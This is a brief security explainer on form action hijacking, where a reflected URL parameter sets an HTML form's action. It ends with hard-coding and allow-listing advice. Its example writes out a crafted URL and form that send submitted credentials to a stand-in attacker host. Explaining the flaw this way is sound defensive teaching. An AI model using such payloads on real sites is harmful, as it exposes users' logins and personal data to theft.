# Form Action Hijacking Overview

## Description
Form Action Hijacking is a vulnerability that occurs when an application allows an attacker to control the `action` attribute of an HTML form via a parameter. This allows the attacker to redirect the submission of sensitive form data—such as login credentials, personal information, or CSRF tokens—to a server under their control.

## How It Works
1. **Parameter Manipulation**: The application reflects a user-supplied parameter directly into the `action` attribute of an HTML `<form>` tag.
2. **Attacker Control**: An attacker crafts a malicious URL containing a parameter that overrides the intended legitimate target URL with their own malicious destination.
3. **Data Exfiltration**: When an unsuspecting user fills out the form and clicks "Submit," the form's data is posted directly to the attacker's server instead of the intended application backend.

## Example
Consider a vulnerable host that dynamically sets the form action based on a URL parameter:
`https://vulnerablehost.com/?url=https://attackersite.com`

This might result in the following HTML:
`<form action="https://attackersite.com" method="post">...</form>`

When the user submits this form, their sensitive input (e.g., username and password) is sent to `https://attackersite.com` rather than the legitimate destination.

## Prevention & Best Practices
* **Hard-code Action URLs**: The most secure approach is to define the `action` attribute of your forms as a static, hard-coded string.
* **Allow-listing**: If the form target must be dynamic, validate the provided value against a strictly defined allow-list of permitted URLs. Never permit arbitrary user input to define the `action` destination.